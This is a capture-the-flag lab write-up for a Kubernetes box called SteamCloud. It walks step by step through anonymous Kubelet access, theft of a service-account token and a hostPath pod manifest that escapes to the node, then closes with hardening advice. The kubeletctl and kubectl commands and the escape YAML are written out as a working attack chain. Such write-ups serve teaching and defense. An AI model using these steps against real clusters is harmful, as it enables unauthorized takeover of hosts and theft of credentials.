# SteamCloud

![SteamCloud](images/machine.jpg)

## Summary

| | |
|---|---|
| **OS** | Linux (Kubernetes / minikube) |
| **Difficulty** | Easy |
| **IP** | 10.129.96.167 |
| **Date** | 2026-12-16 |

SteamCloud is a Kubernetes box. The node runs a single-node cluster (minikube) and exposes the usual control-plane and node ports to the network. The weak spot is the **Kubelet** on port `10250`: it accepts **anonymous** requests, so without any credentials we can list the pods running on the node and execute commands inside them. One pod (`nginx`) lets us run commands as root **inside the container**, which is enough to steal that pod's **service-account token**. That token turns out to have permission to **create pods**, so we schedule a new pod that **mounts the node's root filesystem** (`hostPath: /`) into itself. Reading files from that mount gives us both flags straight off the host — a classic container-to-node escape.

> **Attack path:** anonymous Kubelet API on `:10250` → `kubeletctl pods` lists cluster pods → `kubeletctl scan rce` finds exec-able pods → `kubeletctl exec` in `nginx` = root inside container → steal pod service-account token + CA cert → token can `create` pods → apply a pod mounting `hostPath: /` → read `user.txt` / `root.txt` from the host mount → root

> **New to Kubernetes?** Short glossary used throughout this write-up:
> - **Node** — the Linux machine that actually runs the workloads. Here the target *is* the node.
> - **Pod** — the smallest unit Kubernetes schedules; a wrapper around one or more containers.
> - **Kubelet** — the agent on each node that starts pods and talks to the containers. It listens on `10250`.
> - **API server** — the cluster's front door (port `8443` here); everything you do with `kubectl` goes through it.
> - **Service account (SA)** — the identity a pod uses to talk to the API server. Its credentials (a JWT token + CA cert) are mounted inside the pod at `/var/run/secrets/kubernetes.io/serviceaccount/`.
> - **RBAC** — the permission system that decides what each identity is allowed to do (get/list/create pods, etc.).

## Enumeration

```bash
nmap -sS --open -Pn -p- -T5 10.129.96.167
```

![nmap scan](images/nmap.jpg)

| Port | Service | Notes |
|------|---------|-------|
| 22 | SSH | OpenSSH |
| 2379 | etcd-client | cluster key-value store |
| 2380 | etcd-server | etcd peer port |
| 8443 | https-alt | **Kubernetes API server** |
| 10249 | — | kube-proxy metrics |
| 10250 | — | **Kubelet API** |
| 10256 | — | kube-proxy health |

This port layout is a fingerprint on its own: `2379/2380` (etcd), `8443` (API server) and `10250` (Kubelet) together mean we are looking at a **Kubernetes** node. Opening `https://10.129.96.167:8443/` and inspecting the TLS certificate confirms it — it is issued by **`CN=minikubeCA`**, i.e. a single-node **minikube** cluster. The API server itself rejects us as `system:anonymous`:

![minikube CA on the 8443 certificate](images/minikube-cert.jpg)

The API server is locked down for anonymous users, so the interesting target is the other door into the cluster: the **Kubelet** on `10250`.

## Exploitation / Foothold

### Talking to the Kubelet anonymously

The Kubelet exposes an HTTP API that, when misconfigured, allows **unauthenticated** access. We use [`kubeletctl`](https://github.com/cyberark/kubeletctl) to drive it. First, list the pods the node is running:

```bash
kubeletctl --server 10.129.96.167 pods
```

![kubeletctl lists the cluster pods](images/kubelet-pods.jpg)

Eight pods come back — the control-plane pods in the `kube-system` namespace plus one `nginx` pod in the `default` namespace. The fact that we can list them at all, with no token, already confirms the Kubelet is open.

Next, ask `kubeletctl` which pods we can actually **run commands in** (the Kubelet `exec` endpoint):

```bash
kubeletctl --server 10.129.96.167 scan rce
```

![scanning for exec-able pods](images/kubelet-scan-rce.jpg)

The `nginx` pod (namespace `default`) is marked runnable. We test it:

```bash
kubeletctl exec "id" -p nginx -c nginx --server 10.129.96.167 -n default
# uid=0(root) gid=0(root) groups=0(root)
```

![command execution as root inside the nginx container](images/kubelet-exec-id.jpg)

We have command execution as **root inside the `nginx` container**. That is not root on the node yet — a container is an isolated process, not the host — but it is enough to grab something far more useful: the pod's identity.

### Stealing the service-account token

Every pod is handed its service-account credentials at a fixed path inside the container. We pull the **token** (a JWT) and the cluster **CA certificate**:

```bash
kubeletctl --server 10.129.96.167 -p nginx scan token
```

![service-account token for the nginx pod](images/service-account-token.jpg)

```bash
kubeletctl --server 10.129.96.167 \
  exec "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt" -p nginx -c nginx
```

![the cluster CA certificate](images/ca-cert.jpg)

> **Why this matters:** the API server on `8443` rejected us as anonymous, but it *will* trust a valid service-account token. By stealing `default:default`'s token from inside the pod, we stop being `system:anonymous` and start acting as that service account — a real, authenticated identity in the cluster.

We save the token and CA locally and point `kubectl` at the API server with them:

```bash
export token="eyJhbGciOiJSUzI1NiIsImtpZCI6ImdKM1M2Wl9uNFo3...>"
# paste the PEM block into a file named ca.crt
```

### Checking what the token can do

```bash
kubectl --token=$token --certificate-authority=ca.crt -s=https://10.129.96.167:8443 get pods
kubectl --token=$token --certificate-authority=ca.crt -s=https://10.129.96.167:8443 auth can-i --list
```

![kubectl works and can-i shows pod create rights](images/kubectl-can-i.jpg)

`kubectl get pods` now succeeds, and — the key finding — `auth can-i --list` shows the `default` service account can **`get`, `create` and `list`** pods. In RBAC terms we are a low-privilege identity, but the one verb that matters here is **`create`**: if we can create a pod, we control what that pod gets to mount.

### Escaping to the node with a malicious pod

A pod can ask Kubernetes to mount a path from the **node's own filesystem** into the container, using a `hostPath` volume. There is no sandbox around `hostPath` — mounting `/` hands the pod full read access to the host's disk. We define a pod that mounts the node root at `/root` inside the container:

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: nginxt
  namespace: default
spec:
  containers:
  - name: nginxt
    image: nginx:1.14.2
    volumeMounts:
    - mountPath: /root
      name: mount-root-into-mnt
  volumes:
  - name: mount-root-into-mnt
    hostPath:
      path: /
  automountServiceAccountToken: true
  hostNetwork: true
```

```bash
kubectl --token=$token --certificate-authority=ca.crt -s=https://10.129.96.167:8443 apply -f z0r4.yaml
kubectl --token=$token --certificate-authority=ca.crt -s=https://10.129.96.167:8443 get pods
```

![the malicious pod is created and running](images/malicious-pod.jpg)

The new `nginxt` pod reaches `Running`. Everything under the node's `/` is now visible inside it at `/root`.

> **Why this is root:** the pod runs as root in its container, and `hostPath: /` bridges that root straight onto the host's disk. Reading `/root/root/root.txt` inside the container is reading the node's `/root/root.txt`. The same mount would let an attacker drop an SSH key or a cron job on the host — this box only asks for the flags.

## Flags

With the host filesystem mounted, we read both flags through the Kubelet `exec` endpoint on the new pod:

```bash
kubeletctl exec "cat /root/home/user/user.txt" -p nginxt -c nginxt --server 10.129.96.167 -n default
kubeletctl exec "cat /root/root/root.txt"       -p nginxt -c nginxt --server 10.129.96.167 -n default
```

![user and root flags read from the host mount](images/flags.jpg)

## Conclusion and lessons learned

SteamCloud is a pure Kubernetes box with no web app or binary to exploit — the whole chain is misconfiguration in the cluster itself:

- **Anonymous Kubelet (`10250`).** The Kubelet should never accept unauthenticated requests. Here it let us list pods and exec into them with no credentials, which was the entire foothold. Fix: set `--anonymous-auth=false` and require authn/authz on the Kubelet.
- **Over-permissive service account.** The `default` service account could `create` pods. A workload almost never needs that. Fix: scope RBAC tightly and don't auto-mount the SA token into pods that don't use it.
- **`hostPath` + privileged pods = node takeover.** Being able to create a pod that mounts `hostPath: /` is equivalent to root on the node. Fix: restrict `hostPath` and privileged pods with Pod Security admission / policies.

Key takeaway for someone new to Kubernetes: the attack never "broke" anything — it just chained legitimate features (anonymous Kubelet access → a pod's identity → that identity's permission to create pods → a pod that mounts the host). In a cluster, **what an identity is allowed to do matters more than any single exploit**, which is why RBAC and admission control are where the real defense lives.
